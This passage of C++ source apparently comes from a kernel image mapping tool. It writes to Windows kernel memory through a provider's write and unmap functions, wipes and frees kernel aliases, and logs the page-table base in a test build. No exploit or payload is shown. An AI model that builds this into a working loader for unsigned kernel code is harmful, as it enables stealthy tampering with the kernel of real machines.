        E.Size = allocSize;
        E.Pages = pages;
        E.Active = true;
        *user = reinterpret_cast<void*>(static_cast<uintptr_t>(base));
        *kva = base;
        return true;
    }

    MAPLOAD_LOGF("[-] kmap: failed");
    provider->UnmapKernelPages(base, pages);
    PoolFree(poolVa);
    return false;
}

bool Write(uint64_t kva, const void* data, size_t size)
{
    Entry* E = Find(kva);
    if (!E || !data || !size || size > E->Size) return false;
    auto* provider = ProviderPick();
    if (!provider || !provider->WriteVA) return false;
    return provider->WriteVA(kva, data, static_cast<uint32_t>(size)) != FALSE;
}

bool SealUserAlias(uint64_t kva)
{
    return Find(kva) != nullptr;
}

bool IsMapped(uint64_t kva)
{
    return Find(kva) != nullptr;
}
#endif

bool Free(uint64_t kva)
{
    if (kva && kva == g_secImageBase) return ReleaseSectionView();
#ifdef MAPLOAD_JOB_ONLY
    return false;
#else
    Entry* E = Find(kva);
    if (!E) return false;
    auto* provider = ProviderPick();
    if (!WipeKernelAlias(provider, E->Kva, E->Size)) return false;
    if (provider && provider->UnmapKernelPages)
        provider->UnmapKernelPages(E->Kva, E->Pages);
    AddDeferredFree(E->PoolVa);

    E->Kva = 0;
    E->PoolVa = 0;
    E->Size = 0;
    E->Pages = 0;
    E->Active = false;
    return true;
#endif
}

#ifndef MAPLOAD_JOB_ONLY
void EmergencyCleanup()
{
    auto* provider = ProviderPick();
    for (Entry& E : g_entries)
    {
        if (!E.Active) continue;
        if (provider && provider->UnmapKernelPages)
            provider->UnmapKernelPages(E.Kva, E.Pages);
        AddDeferredFree(E.PoolVa);
        E.Kva = 0;
        E.PoolVa = 0;
        E.Size = 0;
        E.Pages = 0;
        E.Active = false;
    }
}
#endif

#ifdef MAPLOAD_KILL_TEST
void TestDumpState()
{
    MAPLOAD_LOGF("KILLTEST pte=%llX",
                 (unsigned long long)mapload::ptewin::PteBase());
#ifndef MAPLOAD_JOB_ONLY
    for (uint32_t i = 0; i < 8; ++i)
    {
        const Entry& E = g_entries[i];
        if (!E.Active) continue;
        MAPLOAD_LOGF("KILLTEST entry %u pool=%llX alias=%llX pages=%u",
                     i, (unsigned long long)E.PoolVa,
                     (unsigned long long)E.Kva, E.Pages);
    }
#endif
    if (g_secImageBase)
        MAPLOAD_LOGF("KILLTEST secimg base=%llX size=%llX",
                     (unsigned long long)g_secImageBase,
                     (unsigned long long)g_secImageViewSize);
}
#endif

} } // namespace mapload::kmap
